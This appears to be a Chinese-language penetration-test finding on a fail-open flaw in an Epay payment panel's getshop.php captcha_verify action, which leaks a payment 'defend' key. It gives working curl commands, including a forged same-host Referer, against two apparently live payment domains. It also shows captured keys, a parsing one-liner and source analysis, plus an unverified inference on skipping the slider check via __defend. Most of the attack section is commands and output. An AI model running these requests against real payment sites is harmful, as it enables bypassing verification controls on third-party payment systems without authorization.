# 易支付 getshop.php captcha_verify 失败不退出，继续吐出 defend key

## 0. 一句话

`/getshop.php?act=captcha_verify` 在 geetest 校验失败分支只 `echo` 结果、**没有 `exit`**，代码继续往下执行，把 `{"code":0,"key":time().md5(SYS_KEY.$pid.'_'.$trade_no.SYS_KEY).rand()}` 一起输出。这个 md5 就是 `getDefendKey()`；`Pay.php` 用 `substr($defend_result,10,32)` 与它比较来决定是否弹滑块页 —— 即支付前的 defend 门控材料被零凭据泄露。

> 边界先行：**拿到 key 是实测**；"提交 `__defend` 跳过滑块"是源码推断，两轮均未做运行时验证（fact #98474 标记 inferred）。报告必须分开写。

## 1. 实例范围与和既有条目的关系

- 已覆盖实例：`https://pay.bei-bei.shop` 与 `https://pay.bei-bei.com`。两域**共用同一 SYS_KEY**：相同 `pid`/`trade_no` 回吐的 32 位 md5 逐字符相同（`46e48a14c87702fab257a27318384a74`）。
- 两次独立验证：task#220 / finding 2652（.shop + .com 双域、三重对照）；task#221 / finding 2611（.com 单域复现）。二者判据一致，已合并为本条。
- kb#27951 记录 `/user/ajax.php` 与 `/getshop.php` 共用 `checkRefererHost()`（Referer 可伪造）的门控面。本条是同一文件 `getshop.php` 的**另一个 act**（`captcha_verify`）的 **fail-open 控制流缺陷**：失败分支不退出，泄露 defend key，判据不同，不重复。

## 2. 前置

- 目标为彩虹易支付（epay）系面板，`/getshop.php` 可达。
- 零 Cookie / 零账号 / 零 Authorization；`curl -k --noproxy '*'` 直连，串行 ≥2s。
- 必须带**同域** `Referer`（`checkRefererHost()` 只比对 `parse_url(Referer)['host']` 与 `HTTP_HOST`；内容、路径可任意伪造）。
- 一个存在的 `pid`（实测 1000、1001 为真实商户）与任意 `trade_no` 字符串（实测 `BB20261112070444CCC4675E` 可用，格式为该面板的 `BB+日期+随机段`，**无需真实存在**）。

## 3. 复现步骤

### 3.1 负控：无 Referer

```bash
H='https://pay.bei-bei.shop'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify&pid=1000&trade_no=BB20261112070444CCC4675E"
# 期望：200 / 12B / {"code":403}
```

### 3.2 负控：异域 Referer

```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'Referer: https://evil.example/x' \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify&pid=1000&trade_no=BB20261112070444CCC4675E"
# 期望：200 / 12B / {"code":403}
```

排除"有 Referer 即放行"，坐实是 host 比对。

### 3.3 正控：同域 Referer + POST（触发 fail-open）

源码 `getshop.php` L12-13 只读 `$_POST`，故参数放 body 最稳（tb221 记录 GET query 亦命中过，可两条都试）：

```bash
curl -sS -k --noproxy '*' -A "$UA" \
  -H "Referer: $H/user/login.php" -H "Origin: $H" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'pid=1000&trade_no=BB20261112070444CCC4675E' \
  -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/getshop.php?act=captcha_verify"
```

命中：`200` / **147B**，body 是**两段拼接 JSON**（不是合法单 JSON）：

```
{"code":-1,"msg":"<geetest 校验失败文案>"}{"code":0,"key":"<10位time><32位md5><6位rand>"}
```

实测样例（同参两枪，间隔 2s）：

```
{"code":-1,...}{"code":0,"key":"179445688046e48a14c87702fab257a27318384a74135755"}
{"code":-1,...}{"code":0,"key":"179445688346e48a14c87702fab257a27318384a74342498"}
```

判据：出现第二个 JSON 对象本身就是缺 `exit` 的证据 —— 正常失败分支不可能继续输出业务 key。`time()` 段与 `rand()` 段逐枪变化，中间 32 位恒定。

### 3.4 三重确定性对照（证明不是随机数）

| 变更 | 参数 | 32 位 md5 段 |
|---|---|---|
| 基线 | pid=1000, trade_no=BB20261112070444CCC4675E | `46e48a14c87702fab257a27318384a74` |
| 换 trade_no | pid=1000, trade_no=BB20261112079999ZZZ0001 | `eeee48482dca92c40b4b0695c18025ff` |
| 换 pid | pid=1001, trade_no 不变 | `3d76d036…af525a8525af5e3e163`（见失败原因表：材料转录混入空格噪声，以回包为准） |
| 换域 .com | pid/trade_no 不变，Referer 同步换本域 | `46e48a14c87702fab257a27318384a74`（与 .shop 逐字符相同） |

结论：32 位由 `(SYS_KEY, pid, trade_no)` 确定性派生，且两域同 SYS_KEY —— 一旦拿到 SYS_KEY（源码/配置泄露）即可离线算出任意单的 `__defend`。

解析脚本：

```bash
python3 -c "import re,sys;b=sys.stdin.buffer.read();m=re.search(rb'\"key\":\"(\d{10})([0-9a-f]{32})',b);print(m.group(1).decode(),m.group(2).decode() if m else 'NO-KEY')"
```

推导：`getDefendKey()` 定义为 `md5(SYS_KEY . $pid . '_' . $trade_no . SYS_KEY)`；输入固定时输出恒定，与实测一致。

## 4. 源码链路（同版本离线源码）

| 位置 | 代码/行为 |
|---|---|
| `getshop.php:11-21` | `captcha_verify` 校验失败分支 `if($captcha_result !== true){ echo json_encode(['code'=>-1,'msg'=>'验证失败，请重新验证']); }` 后**没有 `exit`/`die`**，继续下落 |
| `functions.php:1166` | `return md5(SYS_KEY . $pid . '_' . $trade_no . SYS_KEY);`（`getDefendKey`） |
| `includes/lib/api/Pay.php:130-133` | `$defend_result=$queryArr['__defend']; $defend_key=getDefendKey($pid,$out_trade_no); if(empty($defend_result)||$defend_key!==substr($defend_result,10,32)) showPayVerifyPage(...);` |

`substr($defend_result, 10, 32)` 正好跳过 `time()` 的 10 位、取出 32 位 md5 —— 与响应 `key` 字段结构严格对应。**推断**：把该 `key` 作为 `__defend` 提交即可让比较通过、跳过滑块页；需运行时验证后再升级结论（本条不超卖）。

## 5. 判据汇总

1. 无 Referer → 12B `{"code":403}`；
2. 异域 Referer → 同样 12B `{"code":403}`；
3. 同域 Referer（+POST body）→ 147B 且 body 为两段 JSON；
4. 第二段含 `"code":0,"key":...`，`key` 长度 48（10 位 time + 32 位 md5 + 6 位 rand），32 位段跨请求一致；
5. 改 pid / trade_no，32 位段严格变化且可复现；跨 `.shop`/`.com` 同参同值；
6. 源码侧 `getDefendKey` 公式与 `substr(...,10,32)` 比对逻辑对得上。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 只有 12B 403 | 没带 Referer，或 Referer 域与 `HTTP_HOST` 不一致（含 www/端口差异） |
| 异域 Referer 反而 200 | 该实例已修 checkRefererHost（或被前置代理改写）；以无 Referer 负控为准 |
| 只有第一段 JSON | 该实例已修（补了 exit），或 act 名/参数不对；也可能参数在 query 而分支只读 `$_POST`，改用 POST body |
| key 长度不是 10+32+6 | 结构变了；按正则容错解析，但必须确认 md5 段稳定 |
| 用不存在的 pid | 可能走不到该分支；先用已确认存在的商户 pid（可用 /api.php 存在性 oracle 标定） |
| 32 位每次都变 | `pid`/`trade_no` 传错或 SYS_KEY 每请求变化；核对参数与实例 |
| 走了代理 | 响应被改写，看到假 403/000；`--noproxy '*'` 重放 |

## 7. 边界

- 已证：fail-open 控制流、defend key 可零凭据获取（仅需可伪造的同域 Referer）、输入变化时严格按 `md5(SYS_KEY.pid_trade_no.SYS_KEY)` 派生、跨 `.shop`/`.com` 同 SYS_KEY。
- 未证：把该 key 作为 `__defend` 提交能否真正跳过 pay_verify 滑块并推进支付（仅源码判据）；两轮验证均未发起任何支付/滑块提交。
- 若后续完成运行时绕过，应另立一条"支付前验证可跳过"的条目，并把本条降为材料面。